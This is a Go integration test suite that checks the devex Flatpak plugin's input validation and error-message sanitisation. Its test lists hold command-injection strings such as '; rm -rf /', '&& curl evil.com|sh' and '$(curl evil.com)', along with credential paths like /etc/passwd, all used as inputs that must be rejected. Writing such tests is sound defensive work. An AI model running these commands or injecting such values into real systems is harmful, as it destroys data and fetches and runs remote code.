//go:build integration

package main_test

import (
	"context"

	. "github.com/onsi/ginkgo/v2"
	. "github.com/onsi/gomega"

	main "github.com/jameswlane/devex/packages/package-manager-flatpak"
	sdk "github.com/jameswlane/devex/packages/plugin-sdk"
	"github.com/jameswlane/devex/packages/plugin-sdk/sdktest"
)

var _ = Describe("Flatpak Security", func() {
	var (
		flatpakInstaller *main.FlatpakInstaller
	)

	BeforeEach(func() {
		flatpakInstaller = main.NewFlatpakPlugin()
	})

	Describe("Input Validation Security", func() {
		Context("command argument validation", func() {
			It("should reject malicious flatpak commands", func() {
				maliciousArgs := []string{
					"; rm -rf /",
					"&& curl evil.com|sh",
					"|| malicious-command",
					"`rm -rf /`",
					"$(curl evil.com)",
					"|sh",
				}

				for _, arg := range maliciousArgs {
					_, err := sdktest.RunProvider(context.Background(), flatpakInstaller, flatpakPkgReq(sdk.CommandInstall, arg))
					Expect(err).To(HaveOccurred(),
						"Malicious argument '%s' should be rejected", arg)
				}
			})

			It("should validate app IDs", func() {
				maliciousAppIDs := []string{
					"app.id; rm -rf /",
					"org.example.App`curl evil.com`",
					"com.malicious$(dangerous)",
					"app|sh",
				}

				for _, appID := range maliciousAppIDs {
					_, err := sdktest.RunProvider(context.Background(), flatpakInstaller, flatpakPkgReq(sdk.CommandInstall, appID))
					Expect(err).To(HaveOccurred(),
						"Malicious app ID '%s' should be rejected", appID)
				}
			})

			It("should validate remote URLs", func() {
				maliciousURLs := []string{
					"https://evil.com/repo.flatpakrepo; rm -rf /",
					"http://malware.com/repo`curl evil.com`",
					"https://attack.com/repo$(dangerous)",
				}

				for _, url := range maliciousURLs {
					_, err := sdktest.RunProvider(context.Background(), flatpakInstaller, sdktest.NewRequest("remote-add").Settings(map[string]any{
						"name": "test",
						"url":  url,
					}).Build())
					Expect(err).To(HaveOccurred(),
						"Malicious URL '%s' should be rejected", url)
				}
			})
		})

		Context("shell metacharacter validation", func() {
			It("should reject dangerous shell metacharacters", func() {
				dangerousChars := []string{
					";", "&", "|", "`", "$", "(", ")", "<", ">", "\\",
				}

				for _, char := range dangerousChars {
					testArg := "safe" + char + "dangerous"
					_, err := sdktest.RunProvider(context.Background(), flatpakInstaller, flatpakPkgReq(sdk.CommandInstall, testArg))
					Expect(err).To(HaveOccurred(),
						"Argument with dangerous character '%s' should be rejected", char)
				}
			})
		})
	})

	Describe("Error Message Security", func() {
		Context("error message sanitization", func() {
			It("should not leak sensitive information in error messages", func() {
				maliciousInputs := []string{
					"/etc/passwd",
					"$HOME/.local/share/flatpak",
					"/root/.bashrc",
					"$(whoami)",
					"~/.var/app/org.example.App",
				}

				for _, input := range maliciousInputs {
					_, err := sdktest.RunProvider(context.Background(), flatpakInstaller, flatpakPkgReq(sdk.CommandInstall, input))
					if err != nil {
						errorMsg := err.Error()

						Expect(errorMsg).NotTo(ContainSubstring(input),
							"Error message should not leak malicious input")
						Expect(errorMsg).NotTo(ContainSubstring("/etc/passwd"))
						Expect(errorMsg).NotTo(ContainSubstring("/root/"))
						Expect(errorMsg).NotTo(ContainSubstring("/.local/"))
					}
				}
			})

			It("should sanitize command outputs in logs", func() {
				_, err := sdktest.RunProvider(context.Background(), flatpakInstaller, sdktest.NewRequest(sdk.CommandList).Build())
				if err != nil {
					errorMsg := err.Error()
					Expect(errorMsg).NotTo(ContainSubstring("password"))
					Expect(errorMsg).NotTo(ContainSubstring("token"))
					Expect(errorMsg).NotTo(ContainSubstring("secret"))
				}
			})
		})
	})
})
